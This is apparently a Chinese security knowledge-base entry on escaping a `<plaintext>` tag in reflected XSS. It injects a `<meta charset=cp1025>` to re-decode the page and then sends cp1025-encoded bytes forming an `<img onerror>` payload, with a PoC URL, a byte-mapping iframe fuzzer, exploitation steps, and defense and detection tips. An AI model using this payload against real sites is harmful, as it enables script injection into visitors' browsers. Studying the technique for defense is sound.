---
id: web-generic-xss-plaintext-escape-meta-charset-cp1025-redecode
title: <plaintext> 截断的反射 XSS 逃逸：前 1024 字节注入 <meta charset=cp1025> 切换页面编码，<plaintext> 字节被按 cp1025 重解码不再是标签，再送 cp1025 字节序列组成 <img onerror> 执行
type: scenario
domain: web
path: web/generic/xss
technique: plaintext-tag-escape-meta-charset-redecode-xss
tags:
- xss
- charset
- encoding
- plaintext
- meta-charset
- cp1025
- html-parser
- filter-bypass
- reflected-xss
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:01:02+08:00'
  notes: 已对照原文核对：gb3212 非法 charset、前 1024 字节 meta 生效优先级、cp1025 映射与 fuzz 探测法、最终 payload 字节序列与原文一致（解码还原为 img src=1 onerror=alert(1) 形态）均与原文一致
url: /docs/web/generic/xss/web-generic-xss-plaintext-escape-meta-charset-cp1025-redecode/
draft: false
kb_aliases:
- plaintext XSS
- plaintext 标签逃逸
- meta charset 切换编码 XSS
- cp1025 XSS
- 字符集差异 XSS
- meta 1024 字节
- 编码切换 反射XSS
---

## 一句话结论

页面把用户输入放在 `<plaintext>` 之后输出（plaintext 之后的标签不再被解析），且响应 `Content-Type` 给的是不存在的字符集（如 `charset=gb3212`）时，可借“HTML 前 1024 字节内的 `<meta charset>` 会切换页面解码编码”的规则逃逸：在输入开头注入 `<meta http-equiv="content-Type" content="text/html; charset=cp1025">` 把页面编码切成 cp1025，原先 ASCII 字节的 `<plaintext>` 在 cp1025 下被解成别的字符、不再开启 PLAINTEXT 状态；再用 cp1025 编码表把 `<img ... onerror>` 的每个字符编码成对应字节送出（如 `<`→`%4c`、`>`→`%6e`、`/`→`%61`），浏览器按 HTML 解析执行。

## 原理

- **原始防护**：`<plaintext><?php echo $_GET["text"];?>`——HTML 的 PLAINTEXT 元素把之后所有内容当纯文本，标签不再解析。
- **响应 charset 无效**：`header("Content-Type: text/html;charset=gb3212");`——`gb3212` 是不存在的编码名。
- **编码判定顺序**（原文梳理的浏览器行为）：
  1. 传输层/BOM 已确认的编码优先；
  2. HTTP 响应头的 `Content-Type: ...; charset=...`——**只有当这个 charset 存在且被支持时才生效**；`gb3212` 不存在，所以跳过；
  3. HTML 前 1024 字节内的 `<meta charset>`/`http-equiv Content-Type`——浏览器按其中的编码解析，且此判定发生在词法解析之前，不受 `plaintext` 影响。
- **编码差异**：`<` 在 UTF-8 里是 `0x3C`，在 EBCDIC 系的 `cp1025` 里同一字节解成别的字符；原本响应里 ASCII 的 `<plaintext>` 在 cp1025 下不再组成 `<plaintext>` 串，PLAINTEXT 状态未开启，后续字节按正常 HTML 解析。
- **构造**：先注 `<meta http-equiv="content-Type" content="text/html; charset=cp1025">`，再按 cp1025 编码表送出目标字符对应的字节。原文给出的 cp1025 映射：`<`=`%4c`、`>`=`%6e`、`/`=`%61`、`(`=`%4d`、`)`=`%5d`、`=`=`%7e`、`;`=`%5e`、`'`=`%7d`（示例：要得到字符 `m` 送 `%94`）。
- **原文排查法**：写 fuzz 页，对 0x00–0xFF 每个字节各发一个 iframe 请求到同字符集的回显页（`game.php` 用 `charset=cp1025`），记录“送什么字节解出什么字符”，据此拼出 payload。

## 触发条件

- 页面把用户输入放在 `<plaintext>` 之后输出（或 plaintext 之后的响应体含输入）。
- `Content-Type` 的 charset 缺失、不存在或不受支持（`<meta charset>` 才能生效）。
- 输入能出现在 HTML 前 1024 字节内（payload 的 meta 就是输入本身的开头）。
- 浏览器支持 cp1025（或其它异类字符集）并按 meta 切换编码。
- 未设置会阻止该路径的等价限制（响应未做输出编码）。

## 利用步骤

1. 确认回显点在 `<plaintext>` 后、响应 charset 非法（如 `gb3212`）。
2. 输入开头放 `<meta http-equiv="content-Type" content="text/html; charset=cp1025">`，观察 `plaintext` 是否“消失”（原文字符集不再是 plaintext 标签）。
3. 用 fuzz 页（iframe 逐字节探测）确认 cp1025 下各字符的字节值。
4. 按映射把 `<img src=1 onerror=alert(1)>` 编成 cp1025 字节串接在 meta 后送出（原文 payload 逐字节即该标签形态，空白等由 cp1025 对应低字节表示）。
5. 观察执行；换 `<script>` 或外带载荷。

## PoC

```text
# 第一步：注入 meta 切换编码（须在 HTML 前 1024 字节内，即 text 参数最前）
<meta http-equiv="content-Type" content="text/html; charset=cp1025">

# 第二步：按 cp1025 字节拼出标签（原文最终 payload）
http://target.example/xss9.php?text=<meta http-equiv="content-Type" content="text/html; charset=cp1025">%4c%89%94%87%01%a2%99%83%7e%f1%01%96%95%85%99%99%96%99%7e%81%93%85%99%a3%4d%f1%5d%0b%6e
```

```js
// 原文 fuzz 思路：对 0x00~0xFF 每个字节发 iframe，记录 cp1025 下解出的字符
for (var i = 0; i < 255; i++) {
  var iframe = document.createElement('iframe');
  iframe.src = 'http://target.example/game.php?text=' + '%' + hex_pad(i); // game.php: charset=cp1025
  document.body.appendChild(iframe);
}
// 例：送 %94 解出字符 m —— 据此建立自己的编码表
```

## 变体与关联

- 变体：其它异类字符集（UTF-7、EBCDIC 其它代码页、Big5 等）在“charset 非法/缺失 + 前 1024 字节 meta”条件下同理。
- 相关：`[[web-generic-xss-utf7-encoding-sniffing-filter-bypass]]`（UTF-7 嗅探绕过过滤）、`[[web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64]]`、`[[web-generic-xss-content-sniff-first-byte-magic-mime]]`（服务端按首字节嗅探，机制不同）。
- 边界：`Content-Type` 声明了有效真实 charset 时 meta 不生效；1024 字节窗口与优先级按浏览器行为。

## 检测与防御

- 修复：`Content-Type` 显式给出有效 `charset=utf-8`（不要给不存在的编码名）；加 `X-Content-Type-Options: nosniff`；输出做 HTML 编码。
- 不要把 `<plaintext>` 当归一化转义手段；不要依赖“非法 charset 会被忽略”的组合。
- 检测：请求中出现 `charset=cp1025`、`<meta http-equiv` 或非常规编码字节；同一端点短时间出现 0x00–0xFF 单字节 fuzz 请求。
